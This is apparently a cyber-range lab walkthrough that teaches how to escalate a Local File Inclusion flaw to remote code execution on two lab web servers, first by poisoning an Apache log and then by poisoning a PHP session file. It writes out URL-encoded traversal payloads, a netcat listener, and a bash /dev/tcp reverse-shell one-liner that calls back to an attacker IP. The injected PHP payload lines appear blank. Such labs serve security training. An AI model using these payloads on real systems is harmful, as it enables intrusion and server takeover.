## INTRODUCTION

In this scenario, we will look at a common web security issue called Local File Inclusion. As described in the scenario Local File Inclusion 101, this vulnerability allows an attacker to include a file, usually by exploiting a "dynamic file inclusion" functionality that is implemented in the target web application. The vulnerability occurs due to the use of user-supplied input without proper validation.

We will go with other methods to exploit LFI and achieve RCE while bypassing some filters. You'll see firsthand how this vulnerability can be used to get RCE and then reverse shell.

The two methods covered are:

- Log Poisoning to RCE
    
- RCE via PHP Sessions
    

## LAB ACCESS GUIDELINES

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI and ssh service for web shell.

|**VM**|**URL/IP**|**Username**|**Password**|
|---|---|---|---|
|Kali|192.168.125.100|rangeadmin|password_CR1|
|WebServer01|http://192.168.125.200|N/A|N/A|
|WebServer02|http://192.168.125.140|N/A|N/A|

For VPN access steps see the Rules section.

## OBJECTIVE

You'll use a Kali VM to access two vulnerable web applications and see how it responds to different inputs. By the end, you will have exploited a Local File Inclusion flaw to get remote command execution. This gives you a practical look at how these attacks work in a controlled setting.

## LOG POISONING TO RCE

Log poisoning is a method of exploiting an LFI vulnerability to achieve RCE. The attack involves injecting malicious, executable code into a server log file and then using the LFI flaw to include and execute that log file. This technique requires that the web server user has read permissions for the log file.

### Step 1: Identifying LFI and Bypassing Filters

First, access WebServer01 at **http://192.168.125.200**. By navigating the site, we can see that clicking "ABOUT US" changes the URL to `?view=about-us.html`, indicating a file inclusion mechanism.

An initial attempt to read `/etc/passwd` directly fails, suggesting a filter is in place. The application likely blocks forward slashes (`/`) to prevent directory traversal. We can often bypass such filters by URL-encoding our payload.

```
Original Payload: ../../../etc/passwd
Encoded Payload: ..%2F..%2F..%2Fetc%2Fpasswd
```

Submitting the encoded payload successfully retrieves the file contents, confirming the LFI vulnerability.

![](https://cdn.cyberranges.com/public/user/6399aa0d915689001d1d7bff/9420d83b_exploitlfi.png)

> |   |   |
> |---|---|
> ||**Remember this key point:** The server-side code was likely using a simple string search to block characters like `/` or `../`. URL encoding (`%2F`) bypasses this because the check happens before the server decodes the URL for processing, allowing the traversal to succeed.|

> |   |   |
> |---|---|
> ||**Reflection Point:** Why was URL encoding necessary to read `/etc/passwd`, and what does this imply about the type of server-side filter in use?|

_Model Answer: The filter was likely blocking specific character sequences like `../` and `/`. URL encoding (`%2F`) transforms these characters so they are not immediately recognized by the basic filter, but they are decoded by the web server before the file path is processed, allowing the traversal to succeed. This implies a simple, blacklist-based string filter rather than a more secure, path normalization approach._

### Step 2: Poisoning the Apache Log File and Achieving RCE

Now we pivot to RCE by targeting the Apache access log at `/var/log/apache2/access.log`. First, we must inject PHP code into this log. We can do this by making a request where the URL path itself contains our payload. The server will log this request, "poisoning" the file.

Using Netcat, we inject a payload to execute `system($_GET['c'])`:

```
nc 192.168.125.200 80
GET / HTTP/1.1
Host: 192.168.125.200
```

> |   |   |
> |---|---|
> ||**Watch out for this:** You must inject the payload into the log file *before* you attempt to include it via the LFI vulnerability. The steps must be performed in the correct order: poison first, then include.|

Next, we use the LFI vulnerability to include the log file, passing the `id` command to our new parameter `c`:

```
..%2f..%2f..%2fvar%2flog%2fapache2%2faccess.log&c=id
```

The command output (`uid=33(www-data)...`) appears at the bottom of the page, confirming RCE.

![](https://cdn.cyberranges.com/public/user/6399aa0d915689001d1d7bff/a88d10f1_getrce.png)

### Step 3: Gaining a Reverse Shell

With RCE confirmed, the final step is to establish a reverse shell. First, set up a listener on your Kali machine:

```
nc -nlvp 4444
```

Then, URL-encode a reverse shell payload and pass it to the `c` parameter in the browser:

```
# Original Payload
bash -c "bash -i >& /dev/tcp/192.168.125.100/4444 0>&1"
Final URL
http://192.168.125.200/index.php?view=..%2f..%2f..%2fvar%2flog%2fapache2%2faccess.log&c=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.125.100%2F4444%200%3E%261%22
```

Executing this will connect a shell from WebServer01 back to your Netcat listener.

![](https://cdn.cyberranges.com/public/user/6399aa0d915689001d1d7bff/8f5a75f3_getshell.png) code Code

## RCE VIA PHP SESSIONS

In this section, we'll explore another vector for LFI exploitation: PHP session files. PHP often stores session data in predictable server locations. If we can find a way to write malicious code into our own session data, we can then use an LFI vulnerability to include that session file and execute the code. This technique is effective because it relies on the application's standard session handling functionality.

### Step 1: Discovering LFI and a Controllable Session Parameter

Access WebServer02 at **http://192.168.125.140**. Navigating to the "Posts" page reveals a URL like `post.php?post=post1.txt`, which is a strong indicator of LFI. As before, we can confirm this by using an encoded payload to read `/etc/passwd`.

Next, we need a way to write data into our session. The homepage has a theme switcher (Dark/Light mode) that sets a `theme` parameter via `set.php`. This user-controlled value is stored in the session file, giving us our injection point.

![](https://cdn.cyberranges.com/public/user/6399aa0d915689001d1d7bff/0d8c1489_blogsite.png)

### Step 2: Poisoning the PHP Session File

Instead of setting a theme, we will pass PHP code to the `theme` parameter. This will write our payload into our session file on the server.

```
http://192.168.125.140/set.php?theme=
```

The session file is stored at `/var/lib/php/sessions/sess_[YOUR_SESSION_ID]`. You can find your session ID (PHPSESSID) in your browser's developer tools (Storage -> Cookies).

> |   |   |
> |---|---|
> ||**Watch out for this:** Your PHPSESSID is unique. You must use the ID from your current browser session, not the example ID from this guide. The session filename on the server will be prefixed with `sess_`.|

> |   |   |
> |---|---|
> ||**Easy to Confuse: Log Poisoning vs. Session Poisoning**|
> 
> While both techniques achieve the same goal, the injection vector is different. In **Log Poisoning**, the payload is written to a general-purpose log file that records external requests (like a URL). In **Session Poisoning**, the payload is written into a file specifically designed to store application state data for a single user's session.

### Step 3: Triggering the Payload for RCE and Reverse Shell

Now, we use the LFI in `post.php` to include our poisoned session file. Remember to URL-encode the path and append your command.

```
# Command to verify RCE
..%2F..%2F..%2F..%2F..%2F..%2Fvar%2Flib%2Fphp%2Fsessions%2Fsess_YOUR_SESSION_ID&h=ls
```

![](https://cdn.cyberranges.com/public/user/6399aa0d915689001d1d7bff/e4b6e7e6_listfiles.png)

With RCE confirmed, set up a Netcat listener and use the same reverse shell payload as before, passing it to the h parameter to get a shell.

```
http://192.168.125.140/post.php?post=..%2F..%2F..%2F..%2F..%2F..%2Fvar%2Flib%2Fphp%2Fsessions%2Fsess_YOUR_SESSION_ID&h=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.125.100%2F4444%200%3E%261%22
```

![](https://cdn.cyberranges.com/public/user/6399aa0d915689001d1d7bff/ca73af30_gotrevshell.png)

> |   |   |
> |---|---|
> ||**Reflection Point:** What is the primary defense against this type of session-based LFI attack?|

_Model Answer: The primary defense is robust input validation. The application should never allow user-supplied data (like the theme parameter) to contain code or special characters. Additionally, session data should be stored outside of the web root and handled with strict permissions to prevent it from being included or accessed directly._

## REFERENCES

Some of the code in this scenario is taken from some open-source projects and modified.

- https://github.com/nikosdano/vulnerable-lfi
    
- https://ctf.zeyu2001.com/2021/metactf-cybergames/custom-blog
    

## CONCLUSION

This scenario demonstrated how a Local File Inclusion vulnerability can be escalated into full system compromise. We progressed from identifying a vulnerable URL parameter to bypassing security filters using URL encoding. From there, we achieved Remote Code Execution through two distinct methods: poisoning an Apache log file and injecting code into a PHP session file. These techniques highlight a critical principle of web security: any user-supplied input that interacts with the file system must be rigorously validated, as even seemingly benign functions like session handling can become a vector for a complete server takeover.

Go ahead and answer the questions provided.